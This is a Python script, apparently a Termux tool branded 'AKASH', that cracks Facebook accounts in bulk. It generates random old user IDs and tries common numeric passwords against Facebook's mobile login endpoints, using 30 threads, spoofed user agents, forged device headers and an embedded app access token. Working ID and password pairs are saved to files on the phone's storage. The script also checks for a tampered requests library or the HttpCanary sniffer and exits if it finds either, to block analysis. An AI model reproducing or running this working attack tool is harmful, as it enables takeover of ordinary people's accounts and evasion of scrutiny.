global loop
import os
import re
import time
import uuid
import hashlib
import random
import string
import requests
import sys
import json
import urllib
from bs4 import BeautifulSoup
from random import randint as rr
from concurrent.futures import ThreadPoolExecutor as tred
from os import system
from datetime import datetime

try:
    os.system('clear')
    print(' \033[38;5;46mAKASH SERVER LOADING....')
    os.system('espeak -a 300 \" AKASH, SERVER, LOADING\"')
    #os.system('pip uninstall requests chardet urllib3 idna certifi -y;pip install chardet urllib3 idna certifi requests')
    #os.system('pip install httpx')
    #os.system('pip install beautifulsoup4')
    print('loading Modules ...\n')
    modules = ['requests', 'urllib3', 'mechanize', 'rich']
    for module in modules:
        try:
            __import__(module)
        except ImportError:
            os.system(f'pip install {module}')
except ImportError:
    pass

try:
    from requests.exceptions import ConnectionError
    from requests import api, models, sessions
    
    api_body = open(api.__file__, 'r').read()
    models_body = open(models.__file__, 'r').read()
    session_body = open(sessions.__file__, 'r').read()
    word_list = ['print', 'lambda', 'zlib.decompress']
    for word in word_list:
        if word in api_body or word in models_body or word in session_body:
            exit()
except:
    pass

class sec:
    def __init__(self):
        paths = ['/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/sessions.py', '/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/api.py', '/data/data/com.termux/files/usr/lib/python3.12/site-packages/requests/models.py']
        for path in paths:
            if os.path.exists(path) and 'print' in open(path, 'r').read():
                self.fuck()
        if os.path.exists('/storage/emulated/0/x8zs/app_icon/com.guoshi.httpcanary.png') or os.path.exists('/storage/emulated/0/Android/data/com.guoshi.httpcanary'):
            self.fuck()
        return None

    def fuck(self):
        print('\033[1;32m Congratulations ! ')
        self.linex()
        exit()

    def linex(self):
        print(f'{W}--------------------------------------------')

method = []
oks = []
cps = []
loop = 0
user = []
X = '\033[1;37m'
rad = '\033[38;5;196m'
G = '\033[38;5;46m'
Y = '\033[38;5;220m'
PP = '\033[38;5;203m'
RR = '\033[38;5;196m'
GS = '\033[38;5;40m'
W = '\033[1;37m'

def windows():
    aV = str(random.choice(range(10, 20)))
    A = f'Mozilla/5.0 (Windows; U; Windows NT {str(random.choice(range(5, 7)))}.1; en-US) AppleWebKit/534.{aV} (KHTML, like Gecko) Chrome/{str(random.choice(range(8, 12)))}.0.{str(random.choice(range(552, 661)))}.0 Safari/534.{aV}'
    bV = str(random.choice(range(1, 36)))
    bx = str(random.choice(range(34, 38)))
    bz = f'5{bx}.{bV}'
    B = f"Mozilla/5.0 (Windows NT {str(random.choice(range(5, 7)))}.{str(random.choice(['2', '1']))}) AppleWebKit/{bz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{bz}"
    cV = str(random.choice(range(1, 36)))
    cx = str(random.choice(range(34, 38)))
    cz = f'5{cx}.{cV}'
    C = f"Mozilla/5.0 (Windows NT 6.{str(random.choice(['2', '1']))}; WOW64) AppleWebKit/{cz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{cz}"
    D = f'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.{str(random.choice(range(1, 7120)))}.0 Safari/537.36'
    return random.choice([A, B, C, D])
def wind():
    chrome_v = str(random.choice(range(120, 131)))
    build_v = str(random.choice(range(5000, 7000)))
    patch_v = str(random.choice(range(100, 250)))
    win_v = random.choice(['10.0', '11.0'])
    A = f"Mozilla/5.0 (Windows NT {win_v}; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_v}.0.{build_v}.{patch_v} Safari/537.36"
    bx = str(random.choice(range(34, 38)))
    bz = f'5{bx}.{str(random.choice(range(1, 36)))}'
    B = f"Mozilla/5.0 (Windows NT {win_v}; WOW64) AppleWebKit/{bz} (KHTML, like Gecko) Chrome/{str(random.choice(range(12, 42)))}.0.{str(random.choice(range(742, 2200)))}.{str(random.choice(range(1, 120)))} Safari/{bz}"
    return random.choice([A, B])



def ____banner____():
    if 'win' in sys.platform:
        os.system('cls')
    else:
        os.system('clear')
    print(' █████  ██   ██  █████  ███████ ██   ██ ')
    print('██   ██ ██  ██  ██   ██ ██      ██   ██ ')
    print('███████ █████   ███████ ███████ ███████ ')
    print('██   ██ ██  ██  ██   ██      ██ ██   ██ ')
    print('██   ██ ██   ██ ██   ██ ███████ ██   ██  V/𝟱.𝟬')
    print('\033[38;5;46m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')
    print('\033[1;91m[\033[1;35m≋\033[1;91m] \033[1;93mOWNER \033[1;91m     :   \033[1;93mAKASH_ON_FIRE')
    print('\033[1;91m[\033[1;35m≋\033[1;91m] \033[1;92mTOOL TYPE \033[1;91m :   \033[1;92mOLD')
    print('\033[1;91m[\033[1;35m≋\033[1;91m] \033[1;94mVERSION \033[1;91m   :   \033[1;94mPREMIUM')
    print('\033[1;91m[\033[1;35m≋\033[1;91m] \033[1;93mWHATSAPP \033[1;91m  :   01622094293')
    print('\033[38;5;46m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')
def creationyear(uid):
    if len(uid) == 15:
        if uid[:10] in ['1000000000']:
            AKASH = '2009'
            return AKASH
        if uid[:9] in ['100000000']:
            AKASH = '2009'
            return AKASH
        if uid[:8] in ['10000000']:
            AKASH = '2009'
            return AKASH
        if uid[:7] in ['1000000', '1000001', '1000002', '1000003', '1000004', '1000005']:
            AKASH = '2009'
            return AKASH
        if uid[:7] in ['1000006', '1000007', '1000008', '1000009']:
            AKASH = '2010'
            return AKASH
        if uid[:6] in ['100001']:
            AKASH = '2010'
            return AKASH
        if uid[:6] in ['100002', '100003']:
            AKASH = '2011'
            return AKASH
        if uid[:6] in ['100004']:
            AKASH = '2012'
            return AKASH
        if uid[:6] in ['100005', '100006']:
            AKASH = '2013'
            return AKASH
        if uid[:6] in ['100007', '100008']:
            AKASH = '2014'
            return AKASH
        if uid[:6] in ['100009']:
            AKASH = '2015'
            return AKASH
        if uid[:5] in ['10001']:
            AKASH = '2016'
            return AKASH
        if uid[:5] in ['10002']:
            AKASH = '2017'
            return AKASH
        if uid[:5] in ['10003']:
            AKASH = '2018'
            return AKASH
        if uid[:5] in ['10004']:
            AKASH = '2019'
            return AKASH
        if uid[:5] in ['10005']:
            AKASH = '2020'
            return AKASH
        if uid[:5] in ['10006']:
            AKASH = '2021'
            return AKASH
        if uid[:5] in ['10009']:
            AKASH = '2023'
            return AKASH
        if uid[:5] in ['10007', '10008']:
            AKASH = '2022'
            return AKASH
        AKASH = ''
        return AKASH
    if len(uid) in [9, 10]:
        AKASH = '2008'
        return AKASH
    if len(uid) == 8:
        AKASH = '2007'
        return AKASH
    if len(uid) == 7:
        AKASH = '2006'
        return AKASH
    if len(uid) == 14:
        if uid[:2] in ['61']:
            AKASH = '2024'
        return AKASH
    AKASH = ''
    return AKASH

def clear():
    os.system('clear')

def linex():
    print('\033[38;5;48m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━')

def BNG_71_():
    ____banner____()
    print('\033[38;5;196m[\033[1;37mA\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mOLD CLONE')
    linex()
    __Jihad__ = input(f'\033[38;5;196m[\033[1;37m★\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mCHOICE  {W}: {Y}')
    if __Jihad__ in ['A', 'a', '01', '1']:
        old_clone()
    else:
        print(f'\n{rad}CHOOSE VALID OPTION... ')
        time.sleep(2)
        BNG_71_()
def old_clone():
    ____banner____()
    print('\033[38;5;196m[\033[1;37mA\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mAll series')
    linex()
    print('\033[38;5;196m[\033[1;37mB\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46m100003/4 series')
    linex()
    print('\033[38;5;196m[\033[1;37mC\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46m2009 series')
    linex()
    _input = input(f'\033[38;5;196m[\033[1;37m✓\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mCHOICE  {W}: {Y}')
    if _input in ['A', 'a', '01', '1']:
        old_One()
    elif _input in ['B', 'b', '02', '2']:
        old_Tow()
    elif _input in ['C', 'c', '03', '3']:
        old_Tree()
    else:
        print(f'\n[×]{rad} Choose Value Option... ')
        BNG_71_()

def old_One():
    user = []
    ____banner____()
    print('\033[38;5;196m[\033[1;37m✓\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mOLD CODE\033[38;5;196m\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46m 2010-2014')
    linex()
    ask = input(f'\033[38;5;196m[\033[1;37m✓\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mSELECT {Y}:{G} ')
    linex()
    ____banner____()
    print('\033[38;5;196m[\033[1;37m✓\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mEXAMPLE\033[38;5;196m\033[1;37m:\033[38;5;196m\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46m 20000 / 30000 / 99999')
    linex()
    limit = input(f'\033[38;5;196m[\033[1;37m✓\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mSELECT {Y}:{G} ')
    linex()
    star = '10000'
    for _ in range(int(limit)):
        data = str(random.choice(range(1000000000, 1999999999 if ask == '1' else 4999999999)))
        user.append(data)
    print('\033[38;5;196m[\033[1;37mA\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mMETHOD 1')
    print('\033[38;5;196m[\033[1;37mB\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mMETHOD 2')
    linex()
    meth = input(f'\033[38;5;196m[\033[1;37m✓\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mCHOICE {W}(A/B): {Y}').strip().upper()
    with tred(max_workers=30) as pool:
        ____banner____()
        print(f'\033[38;5;196m[\033[1;37m✓\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mTOTAL ID FROM CRACK {Y}: {G} {limit}{W}')
        print(f'\033[38;5;196m[\033[1;37m✓\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mUSE AIRPLANE MOD FOR GOOD RESULT{G}')
        linex()
        for mal in user:
            uid = star + mal
            if meth == 'A':
                pool.submit(login_1, uid)
            elif meth == 'B':
                pool.submit(login_2, uid)
            else:
                print(f'{rad}[!] INVALID METHOD SELECTED')
                return

def old_Tow():
    user = []
    ____banner____()
    print(f'\033[666[\033[1;37m✓\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mOld code {Y}:{G} 2010-2014')
    ask = input(f'\033[38;5;196m[\033[1;37m✓\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mSelect {Y}:{G} ')
    linex()
    ____banner____()
    print(f'\033[38;5;196m[\033[1;37m✓\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;46mExample {Y}:{G} 20000 / 30000 / 99999')
    limit = input(f'\033[38;5;196m(\033[1;37m★\033[38;5;196m)\033[1;37m>\033[38;5;196m×\033[1;37m<\033[38;5;46m Select {Y}:{G} ')
    linex()
    prefixes = ['100003', '100004']
    for _ in range(int(limit)):
        prefix = random.choice(prefixes)
        suffix = ''.join(random.choices('0123456789', k=9))
        uid = prefix + suffix
        user.append(uid)
    print('\033[38;5;196m(\033[1;37mA\033[38;5;196m)\033[1;37m>\033[38;5;196m×\033[1;37m<\033[38;5;46mMethod A')
    print('\033[38;5;196m(\033[1;37mB\033[38;5;196m)\033[1;37m>\033[38;5;196m×\033[1;37m<\033[38;5;46mMethod B')
    linex()
    meth = input(f'\033[38;5;196m(\033[1;37m★\033[38;5;196m)\033[1;37m>\033[38;5;196m×\033[1;37m<\033[38;5;46mCHOICE {W}(A/B): {Y}').strip().upper()
    with tred(max_workers=30) as pool:
        ____banner____()
        print(f'\033[38;5;196m(\033[1;37m★\033[38;5;196m)\033[1;37m>\033[38;5;196m×\033[1;37m<\033[38;5;46mTOTAL ID FROM CRACK {Y}: {G} {limit}{W}')
        print(f'\033[38;5;196m(\033[1;37m★\033[38;5;196m)\033[1;37m>\033[38;5;196m×\033[1;37m<\033[38;5;46mUSE AIRPLANE MOD FOR GOOD RESULT{G}')
        linex()
        for uid in user:
            if meth == 'A':
                pool.submit(login_1, uid)
            elif meth == 'B':
                pool.submit(login_2, uid)
            else:
                print(f'{rad}[!] INVALID METHOD SELECTED')
                return

def old_Tree():
    user = []
    ____banner____()
    print(f'\033[38;5;196m(\033[1;37m★\033[38;5;196m)\033[1;37m>\033[38;5;196m×\033[1;37m<\033[38;5;46mOLD CODE {Y}:{G} 2009-2010')
    ask = input(f'\033[38;5;196m(\033[1;37m★\033[38;5;196m)\033[1;37m>\033[38;5;196m×\033[1;37m<\033[38;5;46mSELECT {Y}:{G} ')
    linex()
    ____banner____()
    print(f'\033[38;5;196m(\033[1;37m★\033[38;5;196m)\033[1;37m>\033[38;5;196m×\033[1;37m<\033[38;5;46mEXAMPLE {Y}:{G} 20000 / 30000 / 99999')
    limit = input(f'\033[38;5;196m(\033[1;37m★\033[38;5;196m)\033[1;37m>\033[38;5;196m×\033[1;37m<\033[38;5;46mTOTAL ID COUNT {Y}:{G} ')
    linex()
    prefix = '1000002'
    for _ in range(int(limit)):
        suffix = ''.join(random.choices('0123456789', k=8))
        uid = prefix + suffix
        user.append(uid)
    print('\033[38;5;196m(\033[1;37mA\033[38;5;196m)\033[1;37m>\033[38;5;196m×\033[1;37m<\033[38;5;46m Method A')
    print('\033[38;5;196m(\033[1;37mB\033[38;5;196m)\033[1;37m>\033[38;5;196m×\033[1;37m<\033[38;5;46m Method B')
    linex()
    meth = input(f'\033[38;5;196m(\033[1;37m★\033[38;5;196m)\033[1;37m>\033[38;5;196m×\033[1;37m<\033[38;5;46mCHOICE {W}(A/B): {Y}').strip().upper()
    with tred(max_workers=30) as pool:
        ____banner____()
        print(f'\033[38;5;196m(\033[1;37m\033[38;5;196m)\033[1;37m\033[38;5;196m\033[1;37m\033[1;37mTOTAL ID FROM CRACK {Y}: {G}{limit}{W}')
        print(f'\033[38;5;196m(\033[1;37m\033[38;5;196m)\033[1;37m\033[38;5;196m\033[1;37m\033[1;37mUSE AIRPLANE MOD FOR GOOD RESULT{G}')
        linex()
        for uid in user:
            if meth == 'A':
                pool.submit(login_1, uid)
            elif meth == 'B':
                pool.submit(login_2, uid)
            else:
                print(f'{rad}[!] INVALID METHOD SELECTED')
                return

def login_1(uid):
    global loop
    session = requests.session()
    try:
        sys.stdout.write(f'\r\r\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;196m[\033[1;37mAKASH-M1\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;196m[\033[38;5;192m{loop}\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;196m[\033[1;37mOK\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;196m[\033[38;5;192m{len(oks)}\033[38;5;196m]')
        sys.stdout.flush()
        for pw in ['123456789', '123456', '1234567', '12345678', '1234567890']:
            data = {'adid': str(uuid.uuid4()), 'format': 'json', 'device_id': str(uuid.uuid4()), 'cpl': 'true', 'family_device_id': str(uuid.uuid4()), 'credentials_type': 'device_based_login_password', 'error_detail_type': 'button_with_disabled', 'source': 'device_based_login', 'email': str(uid), 'password': str(pw), 'access_token': '350685531728|62f8ce9f74b12f84c123cc23437a4a32', 'generate_session_cookies': '1', 'meta_inf_fbmeta': '', 'advertiser_id': str(uuid.uuid4()), 'currently_logged_in_userid': '0', 'locale': 'en_US', 'client_country_code': 'US'}
            data.update({'method': 'auth.login', 'fb_api_req_friendly_name': 'authenticate', 'fb_api_caller_class': 'com.facebook.account.login.protocol.Fb4aAuthHandler', 'api_key': '882a8490361da98702bf97a021ddc14d'})
            headers = {'User-Agent': wind(), 'Content-Type': 'application/x-www-form-urlencoded', 'Host': 'graph.facebook.com', 'X-FB-Net-HNI': '25227', 'X-FB-SIM-HNI': '29752', 'X-FB-Connection-Type': 'MOBILE.LTE', 'X-Tigon-Is-Retry': 'False', 'x-fb-session-id': 'nid=jiZ+yNNBgbwC;pid=Main;tid=132;', 'x-fb-device-group': '5120', 'X-FB-Friendly-Name': 'ViewerReactionsMutation', 'X-FB-Request-Analytics-Tags': 'graphservice', 'X-FB-HTTP-Engine': 'Liger', 'X-FB-Client-IP': 'True', 'X-FB-Server-Cluster': 'True', 'x-fb-connection-token': 'd29d67d37eca387482a8a5b740f84f62'}
            res = session.post('https://b-graph.facebook.com/auth/login', data=data, headers=headers, allow_redirects=False).json()
            if 'session_key' in res:
                print(f'\r\r\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;196m[\033[1;37mAKASH\033[38;5;196m] \033[1;97m• \033[38;5;46m{uid} \033[1;97m• \033[38;5;46m{pw} \033[1;97m• \033[1;37m{creationyear(uid)}')
                open('/sdcard/AKASH-OLD-M1-OK.txt', 'a').write(uid + '|' + pw + '\n')
                oks.append(uid)
                return
            if 'www.facebook.com' in res.get('error', {}).get('message', ''):
                print(f'\r\r\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;196m[\033[1;37mAKASH\033[38;5;196m] \033[1;97m• \033[38;5;46m{uid} \033[1;97m• \033[38;5;46m{pw} \033[1;97m• \033[38;5;45m{creationyear(uid)}')
                open('/sdcard/AKASH-OLD-M1-OK.txt', 'a').write(uid + '|' + pw + '\n')
                oks.append(uid)
                return
    except Exception:
        pass
    loop += 1
    time.sleep(5)

def login_2(uid):
    global loop
    sys.stdout.write(f'\r\r\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;196m[\033[1;37mAKASH-M2\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;196m[\033[38;5;192m{loop}\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;196m[\033[1;37mOK\033[38;5;196m]\033[1;37m\033[38;5;196m\033[1;37m\033[38;5;192m{len(oks)}\033[38;5;196m]')
    try:
        for pw in ['123456789', '123456', '1234567', '12345678', '1234567890']:
            with requests.Session() as session:
                headers = {'x-fb-connection-bandwidth': str(rr(20000000, 29999999)), 'x-fb-sim-hni': str(rr(20000, 40000)), 'x-fb-net-hni': str(rr(20000, 40000)), 'x-fb-net-hni': str(rr(20000, 40000)), 'x-fb-connection-quality': 'EXCELLENT', 'x-fb-connection-type': 'cell.CTRadioAccessTechnologyHSDPA', 'user-agent': wind(), 'content-type': 'application/x-www-form-urlencoded', 'x-fb-http-engine': 'Liger'}
                po = session.get('https://b-api.facebook.com/method/auth.login?format=json&email=' + str(uid) + '&password=' + str(pw) + '&credentials_type=device_based_login_password&generate_session_cookies=1&error_detail_type=button_with_disabled&source=device_based_login&meta_inf_fbmeta=%20¤tly_logged_in_userid=0&method=GET&locale=en_US&client_country_code=US&fb_api_caller_class=com.facebook.fos.headersv2.fb4aorca.HeadersV2ConfigFetchRequestHandler&access_token=350685531728|62f8ce9f74b12f84c123cc23437a4a32&fb_api_req_friendly_name=authenticate&cpl=true', headers=headers).json()
                if 'session_key' in str(po):
                    print(f'\r\r\033[38;5;196m[\033[1;37mAKASH\033[38;5;196m] \033[1;97m• \033[38;5;46m{uid} \033[1;97m• \033[38;5;46m{pw} \033[1;97m• \033[38;5;45m{creationyear(uid)}')
                    open('/sdcard/AKASH-OLD-M2-OK.txt', 'a').write(uid + '|' + pw + '\n')
                    oks.append(uid)
                    return
                if 'session_key' in po:
                    print(f'\r\r\033[38;5;196m[\033[1;37mAKASH\033[38;5;196m] \033[1;97m= \033[38;5;46m{uid} \033[1;97m= \033[38;5;46m{pw} \033[1;97m= \033[38;5;45m{creationyear(uid)}')
                    open('/sdcard/AKASH-OLD-M2-OK.txt', 'a').write(uid + '|' + pw + '\n')
                    oks.append(uid)
                    return
    except Exception as e:
        pass
    loop += 1

if __name__ == '__main__':
    BNG_71_()
